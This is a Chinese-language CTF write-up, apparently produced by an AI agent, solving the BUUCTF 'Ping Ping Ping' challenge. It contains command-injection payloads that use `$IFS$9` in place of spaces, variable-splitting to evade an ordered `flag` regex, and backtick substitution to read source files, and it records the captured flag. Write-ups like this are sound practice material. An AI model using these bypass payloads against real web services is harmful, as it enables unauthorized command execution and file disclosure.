# [GXYCTF2019] Ping Ping Ping · 空格与「顺序正则」的等价改写

- 日期：2026-11-12（Agent 连做第 4 题）
- 方向：Web / 命令注入 + 过滤绕过（BUUCTF 练习场）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{e28d89dd-ca61-4336-a7de-af2bd6dba42f}`

## 信号

1. `?ip=127.0.0.1` 回 busybox ping 输出（`<pre>` 回显）。
2. `ip=127.0.0.1;echo CTFPROBE44` → `fxck your space!`；`ip=127.0.0.1;echo$IFS$9CTFPROBE44` → 回显 `CTFPROBE44` → **`;` 可用，空格被禁，`$IFS$9` 可造空格**。
3. `ip=127.0.0.1;cat$IFS$9flag.php` → `fxck your flag!`；`ip=127.0.0.1;ls` → `flag.php / index.php`。
4. 用反引号 `cat$IFS$9\`ls\`` 顺带读出 `index.php` 源码，确认过滤是 `preg_match("/.*f.*l.*a.*g.*/", $ip)` —— 不是禁「flag 这个词」，而是**按顺序出现 f、l、a、g 就拦**。

## 假设与排序

- **H1**：命令注入 + 两层字符过滤；突破口是「换一条等价写法」，不是找绕过字典。
- H2：`;` 被禁、只有 `|` 能用 → 由探针排除（`;` 与 `|` 都能追加 echo）。
- H3：flag 在别的文件/环境变量 → `ls` 已显示 `flag.php`，先验低。

## 最小验证

先画规则（上面 3 条探针各有明确文案，能区分「空格被拦」「关键字被拦」「执行成功」三种状态），再只改一个变量构造：

| 构造 | 结果 |
|---|---|
| `;a=g;cat$IFS$9fla$a.php` | `$flag = "CTF2{...}"` |
| `;b=ag;cat$IFS$9fl$b.php` | 同上（另一种拆法） |
| `;cat$IFS$9\`ls\`` | 同时读出 `flag.php` 与 `index.php` 源码，反证过滤正则 |

## 突破口

`/.*f.*l.*a.*g.*/` 的弱点是**只约束顺序、不要求连续**。把 `g` 提到 `f` 之前（`a=g` 在前，`fla$a.php` 在后），整串里 f 之后不再有 g，正则自然不匹配，而 shell 变量展开后仍是 `cat flag.php`。等价改写 = 保持语义、改变提交串的形状。

## 弯路 / 陷阱

- 复用 `web_classic_inject.py --mode cmd --probe` 时四种分隔符全报 False，差点误判「分隔符被禁」——**探针 payload 自带空格，先被空格过滤拦了**。陷阱是「探针本身不满足过滤条件」，不是目标没漏洞；修法是让探针也用 `$IFS$9`。
- 别一上来套 `fla*.php`：`*` 与 `?` 都在符号黑名单里。

## 沉淀

- 新增 playbook「顺序正则过滤 · 拆词 + $IFS」，`reasoning.md` 补「过滤词表≠能力边界」与「探针自身要满足过滤条件」。
- 新工具 `scripts/web_cmd_bypass.py`（`--probe` 画规则、拆词/反引号等价改写）。
